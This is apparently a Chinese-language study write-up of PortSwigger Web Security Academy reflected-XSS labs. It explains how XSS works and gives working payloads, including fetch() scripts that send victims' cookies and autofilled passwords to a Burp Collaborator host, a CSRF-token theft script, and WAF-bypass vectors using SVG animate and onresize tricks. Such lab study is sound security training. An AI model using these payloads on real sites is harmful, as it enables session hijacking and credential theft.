---
title: XSS
date: 2026-12-24
---
# XSS（跨站脚本攻击）

## 什么是XSS
跨站脚本攻击（XSS）是一种网络安全漏洞，它能让攻击者干扰用户与存在漏洞的应用程序之间的交互。这类漏洞可以绕过同源策略，而该策略原本用于隔离不同网站。跨站脚本漏洞通常能让攻击者冒充受害者用户，执行该用户能执行的任何操作，并访问该用户的任何数据。如果受害用户在产品内拥有较高的访问权限，攻击者就可能完全控制该产品的全部功能和所有数据。

## XSS 是如何工作的
跨站脚本攻击通过操纵存在漏洞的网站，让网站向用户返回恶意的 JavaScript，从而达到攻击目的。恶意代码一旦在受害者的浏览器中执行，攻击者就可能完全破坏受害者与该应用的交互。

## XSS的概念验证
你可以注入一个载荷，让浏览器执行任意 JavaScript，以此确认大多数 XSS 漏洞。长期以来，用 `alert()` 函数来达成这个目的是常见做法，因为它够短、无害，而且一旦成功调用几乎不可能错过。事实上，在模拟受害者的浏览器里调用 `alert()`，就解决了我们大多数 XSS 实验室的问题。
不幸的是，如果你用 Chrome，会有个小问题。从 92 版起（2021 年 7 月 20 日），跨源 iframe 被禁止调用 `alert()`。由于这类 iframe 常被用来构造更高级的 XSS 攻击，有时你需要改用替代的 PoC 载荷。这种情况下我们推荐 `print()` 函数。如果你对这个变化以及我们推荐它的原因感兴趣，可以看看我们关于这一主题的博客文章。
由于我们实验室里的模拟受害者用的是 Chrome，我们修改了受影响的实验室，使它们用 `print()` 也能通过。我们在说明书的对应位置标明了这一点。

## XSS攻击的类型有哪些？
XSS 攻击主要有三种类型：
- **反射型 XSS**：恶意脚本来自当前 HTTP 请求。
- **存储型 XSS**：恶意脚本来自网站数据库。
- **DOM 型 XSS**：漏洞存在于客户端代码而不是服务器端代码中。

## 反射型XSS
### 什么是反射型xss？
当应用程序接收到 HTTP 请求中的数据，并以不安全的方式把这些数据包含进即时响应里，就会产生反射型跨站脚本（也称 XSS）。
假设一个网站有一个搜索功能，它通过 URL 参数接收用户提供的搜索词：

```
https://insecure-website.com/search?term=gift
```

应用程序在对此 URL 的响应中回显了这个搜索词：

```html
<p>You searched for: gift</p>
```

假设应用程序不对数据做其他处理，攻击者就可以构造如下攻击：

```
https://insecure-website.com/search?term=<script>/*+Bad+stuff+here...+*/</script>
```

此 URL 会生成如下响应：

```html
<p>You searched for: <script>/* Bad stuff here... */</script></p>
```

如果应用程序的其他用户请求攻击者的 URL，那么攻击者提供的脚本将在受害者用户的浏览器中执行，并结合其与应用程序的会话情境。

### 例1：将 XSS 映射到 HTML 上下文中，且未编码
用 `<script>alert(1)</script>` 就过了

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_24_1.png)

### 反射型 XSS 攻击的影响
如果攻击者能控制受害者浏览器中执行的脚本，通常就足以完全控制该用户。攻击者可以：
- 在应用中执行该用户能执行的任何操作。
- 查看该用户能查看的任何信息。
- 修改该用户能修改的任何信息。
- 与其他用户交互，包括看起来是受害者本人发起的恶意攻击。
攻击者可以通过多种方式诱导受害者发出自己构造的请求，来实施反射型 XSS 攻击：把链接放在自己控制的网站上，或放在允许用户生成内容的网站上，或者通过电子邮件、推特等消息渠道发送。攻击可以直接针对某个已知用户，也可以是无差别地针对应用的任何用户。
由于这类攻击需要外部传递机制，反射型 XSS 的影响通常小于存储型 XSS；后者的攻击可以完全在受影响的站点内部完成。

## 利用跨站脚本漏洞
传统上，证明发现 XSS 漏洞的方法是调用 `alert()` 函数弹出一个窗口。这并不是因为 XSS 与弹窗有什么关系，只是用来证明你能在某个域上执行任意 JavaScript。你可能会注意到有人使用 `alert(document.domain)`，这是明确表明 JavaScript 运行在哪个域上的方式。
有时你还想更进一步，用一个完整的 PoC 漏洞利用来证明 XSS 漏洞确实存在。本节将讨论利用 XSS 漏洞的三种最流行也最强大的方式。

### 利用 XSS 窃取 Cookie
窃取 cookie 是利用 XSS 的传统手段。大多数 Web 应用程序都用 cookie 处理会话。你可以利用跨站脚本漏洞，把受害者的 cookies 发送到自己的域名，再手动把 cookie 注入浏览器，冒充受害者。
实践中，这种方法有几个明显的局限：
- 受害者可能没有登录。
- 许多应用用 `HttpOnly` 标志让 Cookie 不对 JavaScript 可见。
- 会话可能因其他因素被锁定，比如用户的 IP 地址。
- 会话可能在你劫持它之前就已经超时。


## 例2：利用跨站脚本窃取 Cookie
这题让我们利用 XSS 去获取 Cookie，我们用 BP 的 Collaborator，payload 用
```html
<script>
fetch('https://BURP-COLLABORATOR-SUBDOMAIN', {
  method: 'POST',
  mode: 'no-cors',
  body: document.cookie
});
</script>
```

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_25_1.png)

然后我们在 Collaborator 的 HTTP 中可以看到用户触发了 XSS payload，将 Cookie 发给了 Collaborator。我们可以在请求包中看到 Cookie

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_25_2.png)

然后带着 Cookie 访问就可以了

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_25_3.png)

利用跨站脚本捕获密码
如今，许多用户都有密码管理器，会自动填充他们的密码。你可以利用这一点，输入密码，读出自动填充的密码，并将其发送到你自己的域名。这种技术避免了大部分与盗取 Cookie 相关的问题，甚至还能访问受害者重复使用同一密码的所有其他账户。
该技术的主要缺点是，它仅适用于拥有执行密码自动填充功能的密码管理器的用户。（当然，如果用户没有保存密码，你仍然可以通过本地钓鱼攻击尝试获取他们的密码，但这并不完全相同。）

## 例3：利用跨站脚本捕获密码

这题和例2的原理一样，不过 payload 用

```html
<input name=username id=username>
<input type=password name=password onchange="if(this.value.length)fetch('https://BURP-COLLABORATOR-SUBDOMAIN',{
method:'POST',
mode: 'no-cors',
body:username.value+':'+this.value
});">
```

然后在 Collaborator 获取账号和密码
![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_25_4.png)

## 利用跨站脚本绕过 CSRF 保护
XSS 使攻击者能够在网站上完成几乎所有合法用户能做的事情。通过在受害者的浏览器中执行任意 JavaScript，XSS 允许你像受害者用户一样执行各种操作。例如，你可以让受害者发送消息、接受好友请求、提交源代码仓库的后门，或者转移一些比特币。
有些网站允许已登录的用户无需重新输入密码即可更改邮箱地址。如果你在这些网站上发现了 XSS 漏洞，就可以利用它来窃取 CSRF 令牌。通过令牌，你可以将受害者的电子邮件地址更改为你控制的邮箱。然后你可以触发密码重置以获取账户访问权限。
这种攻击方式将 XSS（用来窃取 CSRF 令牌）与 CSRF 通常针对的功能结合在一起。传统 CSRF 是一种“单向”漏洞，攻击者可以诱使受害者发送请求但无法看到响应，而 XSS 则支持“双向”通信。这使得攻击者既能发送任意请求，又能读取响应，从而形成一种绕过反 CSRF 防御的混合攻击。
（CSRF 令牌对 XSS 无效，因为 XSS 允许攻击者直接从响应中读取令牌值。）

## 例4：利用 XSS 绕过 CSRF 防御
用以下payload，
```html
<script>
var req = new XMLHttpRequest();
req.onload = handleResponse;
req.open('get','/my-account',true);
req.send();
function handleResponse() {
    var token = this.responseText.match(/name="csrf" value="(\w+)"/)[1];
    var changeReq = new XMLHttpRequest();
    changeReq.open('post', '/my-account/change-email', true);
    changeReq.send('csrf='+token+'&email=test@test.com')
};
</script>
```
## 不同情境下的反射 XSS
反射跨站脚本有许多不同的类型。应用响应中所反射数据的位置决定了利用该数据所需的有效载荷类型，也可能影响漏洞的影响。

此外，如果应用程序在提交的数据被反映之前对其进行任何验证或其他处理，这通常会影响所需的 XSS 负载类型。



## 跨站脚本上下文

测反射型 XSS 和存储型 XSS，关键是：

- 找出你的输入被写进响应的哪个位置，以及它落在该位置的哪种 HTML 结构里（标签之间、属性值里、`<script>` 里……）。
- 看服务端对这些字符做了什么处理：是原样输出、编码转义、删改字符，还是直接拦截请求。
- 根据前两步的判断写出能生效的 payload，发出去试，看浏览器是否真的执行
  

## 例5：HTML 上下文中的反射型 XSS，大部分标签和属性被 WAF 屏蔽

该题目要求我们在受害者的浏览器中调用print()函数，所以我们需要先测试哪些标签是WAF没有拦截的

我们在 https://portswigger.net/web-security/cross-site-scripting/cheat-sheet 中获得标签的字典，然后用bp的爆破，测试哪些标签是200的

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_28_1.png)

测试结果发现 `<body>` 放行（`<xss>` 是自定义标签，黑名单不含任意自定义名也放行，但自定义标签上的onresize不会触发，本题可用的载体只有body）

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_28_2.png)

然后再获取事件属性的字典，测试哪些事件属性是不拦截的

爆破完后发现普通属性（id、class、style等）大多也不拦截，但不执行JS；事件属性里只有onresize放行，该属性在视口（窗口或iframe）尺寸发生改变的时候会触发，body上的onresize等价于window.onresize

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_28_3.png)

我们可以测试一下，我们输入一下payload：

```html
<body onresize = print()>
```

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_28_4.png)

然后我们手动改变窗口的大小就触发print()了

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_28_5.png)

那接下来就要把题目提供的漏洞利用服务器的body替换成我们的payload，payload的思路是在我们的漏洞利用服务器中用 `<iframe>` 嵌入一个url，这个url的内容是刚刚那个修改窗口大小就能触发payload的那个url。然后在 `<iframe>` 中用onload=this.style.width='100px' 自动调整这个视窗的大小来触发onresize，然后在受害者的浏览器中触发了print()了

所以payload是：

```html
<iframe src='https://0adb00e604975adb808a2690009a00a9.web-security-academy.net/?search=<body+onresize+%3D+print%28%29>' onload=this.style.width='100px'>
```

然后点击发给受害者就可以了，受害者会点击我们的url，然后自动触发其中的payload

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_28_6.png)

我们的搜索内容被原样回显进 `<h1>` 的文本节点，且没有做 HTML 编码，所以 `<body onresize = print()>` 会被浏览器当成起始标签解析。由于页面里已经有一个 body，解析器不会新建元素，而是把这个标签上的 onresize 属性合并到已有的 body 上；body 的 onresize 等价于 window.onresize。

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_28_7.png)

此时处理器只是挂上，还没执行；要等文档视口大小发生变化时才会调用 print()（我们手动或者onload自动调整大小）

## 例6：HTML 上下文中的反射型 XSS，除自定义标签外的所有标签都被 WAF 屏蔽

该题 WAF 拦截了所有标准 HTML 标签，但没有过滤属性，我们可以使用一个自定义的标签例如 `<flag>`

浏览器解析时不校验标签名，未知标签照样当作 HTML 元素解析，属性也照常处理；当属性名是规范定义的事件处理器（如 onfocus）时，浏览器会把它的值编译成事件处理函数挂到元素上，等事件发生才执行。

所以我们使用onfocus，onfocus这个属性会在元素被聚焦的时候触发，所以我们用tabindex=1让这个原本不可聚焦的自定义标签变得可聚焦，用id=x给它一个标识，然后在url末尾加上#x，浏览器加载后会找到id=x的元素并聚焦它，焦点落到这个元素上，就触发我们的payload。

所以我们用：

```html
<flag id=x tabindex=1 onfocus = alert(document.cookie) >
```

这时候我们访问url：

```text
https://0a390059042c14d0803d6cbd002a0032.web-security-academy.net/?search=%3Cflag+id%3Dx+tabindex%3D1+onfocus+%3D+alert%28document.cookie%29+%3E#x
```

就可以触发payload了

然后把漏洞利用服务器的body更换一下：

```html
<script>
location = 'https://0a390059042c14d0803d6cbd002a0032.web-security-academy.net/?search=%3Cflag+id%3Dx+tabindex%3D1+onfocus+%3D+alert%28document.cookie%29+%3E#x'
</script>
```

然后点 Deliver exploit to victim 发给受害者就可以了

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_28_8.png)

## 例 7：带事件处理程序和属性被阻止的反射 XSS

该题禁用了所有 on* 开头的属性，同时对标签做了拦截。目标是让我们在 HTML 里注入一个可点击的元素，并诱导管理员去点击它。payload 里的 Click me 只是点击区的显示文字，叫什么都行，只要看得见、点得中。

用字典爆破探测后，`<svg>`、`<a>`、`<animate>`、`<image>`、`<title>` 这几个标签能通过过滤。注意这只是字典探到的可存活集合，不等于完整白名单；而且状态码 200 只说明没被 WAF 拦，标签是否真的留在页面里还要看回显。

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_28_9.png)

继续测试发现 href= 这个属性同样会被 WAF 拦截（所有 on* 事件属性和 href 属性都被剥掉）。

`<svg>` 是 HTML 里内联 SVG 矢量图形的容器元素，它的常规用法是这样的：

```html
<svg width="100" height="100">
  <circle cx="50" cy="50" r="30" fill="#000000" />
</svg>
```

效果是这样的：

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_28_10.png)

HTML 解析器读到 `<svg>` 时会从 HTML 解析模式切换到 foreign content 模式，其子树按 SVG 命名空间解析，所以 `<svg>` 内部还能嵌入 `<a>`、`<animate>`、`<text>` 这些 SVG 元素。`<a>` 是锚元素，它有一个 href 属性：

正常用法是这样的：

```html
<a href="https://www.baidu.com">baidu</a>
```

点击 "baidu" 就会访问 `https://www.baidu.com`

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_28_11.png)

但在该题中 href= 也在黑名单里，而 `<animate>` 可以使用。`<animate>` 的作用是按时间轴改变指定属性的值，所以可以用：

```html
<animate attributeName=href values=javascript:alert(1) />
```

意思是把父元素（这里是 `<a>`）的 href 属性值改成 javascript:alert(1)。

这里的关键是过滤层看不到 href= 这个字符串：href 是 attributeName 的值，不是属性名，等浏览器渲染时属性才被写上去，过滤已经结束了。

javascript: 是导航目标，必须有一次真实点击才会执行，所以还要加一个可见、可点击的文字区域：

```html
<text x="20" y="20">Click me</text>
```

所以 payload 就是：

```html
<svg><a><animate attributeName=href values=javascript:alert(1) /><text x="20" y="20">Click me</text></a></svg>
```

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_28_12.png)

## 例 8：反射 XSS，允许一定的 SVG 标记

该题仍然用 WAF 拦截了大部分标签，实测能通过的标签是 `<svg>`、`<animateTransform>`、`<image>`、`<title>`，属性方面，事件属性里只剩 onbegin 可用。本次 payload 只用到 `<svg>` 和 `<animateTransform>`。

`<animateTransform>` 是 SVG 的变换动画元素，它支持 begin、onbegin 这些属性。begin 指定动画开始的时刻（相对 SVG 文档时间轴），写 begin="1s" 表示时间轴到 1 秒时动画开始；不写则默认 0s，页面渲染即开始。时间到达 begin 那一刻，动画启动并派发 beginEvent，也就是 onbegin 里的 JS 开始执行。

所以构造简单 payload：

```html
<svg><animateTransform begin="1s" onbegin="alert(1)"></svg>
```

写成 `<svg><animateTransform onbegin="alert(1)"></svg>` 也可以

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_28_13.png)

